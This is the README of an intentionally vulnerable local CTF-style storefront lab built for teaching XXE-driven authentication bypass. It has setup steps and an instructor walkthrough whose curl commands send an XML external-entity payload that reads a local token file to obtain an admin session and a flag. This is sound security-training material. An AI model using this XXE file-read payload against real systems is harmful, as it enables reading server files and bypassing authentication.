# Praga Cigars Local Auth Lab

This is an intentionally vulnerable local CTF-style storefront. It contains a hidden
legacy XML authentication route for practicing XXE-driven authentication bypass.

Do not deploy this app to a public environment. The XML route is disabled when
`NODE_ENV=production`, but the project is still meant for local security training only.

## Run

```bash
npm install
npm run dev
```

Open the local URL printed by Next.js. If port `3000` is already in use, this
project may run at `http://localhost:3001`.

## Run with Docker

The Compose service starts the intentionally vulnerable lab in development mode,
binds it to localhost only, and exposes it at `http://localhost:3000`:

```bash
docker compose up --build -d
docker compose logs -f autz-lab
```

If port `3000` is already in use, choose another localhost port:

```bash
AUTZ_PORT=3003 docker compose up --build -d
export LAB_URL="http://localhost:3003"
```

Stop the lab with:

```bash
docker compose down
```

Do not change the port binding to `0.0.0.0` or deploy this lab to a public host.

The final `Dockerfile` stage is a production image. It can be built separately,
but production mode intentionally disables the vulnerable XML route:

```bash
docker build -t autz-lab:production .
docker run --rm -p 127.0.0.1:3002:3000 autz-lab:production
```

## Demo Credentials

The normal login flow uses:

- Username: `demo`
- Password: `demo`

That account is intentionally non-admin. The admin area is available at `/admin`
only after the lab bypass creates an admin session.

## Lab Notes

- Storefront pages are public.
- `/api/auth/login` is the safe JSON login route.
- `/api/auth/xml` is the intentionally vulnerable local lab route.
- `/api/auth/logout` clears the local session cookie.

## Instructor Exploit Walkthrough

Use this only against your own local lab instance. The vulnerable endpoint is
intentionally available in development mode so instructors can demonstrate how
unsafe XML entity expansion can become an authentication bypass.

1. Start the app:

```bash
npm run dev
```

2. Set the lab URL. Use port `3000` for Docker Compose, or adjust it if the
   local Next.js process prints a different port:

```bash
export LAB_URL="http://localhost:3000"
```

3. Confirm the normal demo account is not admin:

```bash
curl -i -c /tmp/autz-demo.cookie \
  -H 'content-type: application/json' \
  -d '{"username":"demo","password":"demo"}' \
  "$LAB_URL/api/auth/login"

curl -s -b /tmp/autz-demo.cookie "$LAB_URL/admin" | grep -E 'Admin access required|AUTZ'
```

Expected result: the page contains `Admin access required`, not the flag.

4. Send the XXE payload to the hidden legacy XML auth route:

When the lab runs through Docker Compose, the XML parser reads files inside the
container. Use the container path below. For a direct `npm run dev`, keep using
`TOKEN_FILE="$(pwd)/lab-secrets/admin-token.txt"` instead.

```bash
TOKEN_FILE="/app/lab-secrets/admin-token.txt"

cat > /tmp/autz-xxe.xml <<XML
<?xml version="1.0"?>
<!DOCTYPE login [
  <!ENTITY lab SYSTEM "file://$TOKEN_FILE">
]>
<login>
  <username>admin</username>
  <token>&lab;</token>
</login>
XML

curl -i -c /tmp/autz-admin.cookie \
  -H 'content-type: application/xml' \
  --data-binary @/tmp/autz-xxe.xml \
  "$LAB_URL/api/auth/xml"
```

Expected result: the response returns `{"ok":true,"role":"admin"}` and sets an
`autz_session` cookie.

5. Use the admin cookie to open the restricted page:

```bash
curl -s -b /tmp/autz-admin.cookie "$LAB_URL/admin" | grep -E 'Welcome, admin|AUTZ'
```

Expected result:

```text
Welcome, admin
AUTZ{xxe_auth_bypass_lab}
```

6. Optional cleanup after all lab checks:

```bash
curl -i -X POST -b /tmp/autz-admin.cookie "$LAB_URL/api/auth/logout"
rm -f /tmp/autz-demo.cookie /tmp/autz-admin.cookie /tmp/autz-xxe.xml
```

## Production Guard Check

The vulnerable XML route is blocked when the app runs in production mode:

```bash
npm run build
npm run start -- -p 3002
```

In another terminal:

```bash
TOKEN_FILE="$(pwd)/lab-secrets/admin-token.txt"

cat > /tmp/autz-xxe.xml <<XML
<?xml version="1.0"?>
<!DOCTYPE login [
  <!ENTITY lab SYSTEM "file://$TOKEN_FILE">
]>
<login>
  <username>admin</username>
  <token>&lab;</token>
</login>
XML

curl -i -H 'content-type: application/xml' \
  --data-binary @/tmp/autz-xxe.xml \
  "http://localhost:3002/api/auth/xml"
```

Expected result: `403 Forbidden` with `Legacy XML authentication is disabled in production.`
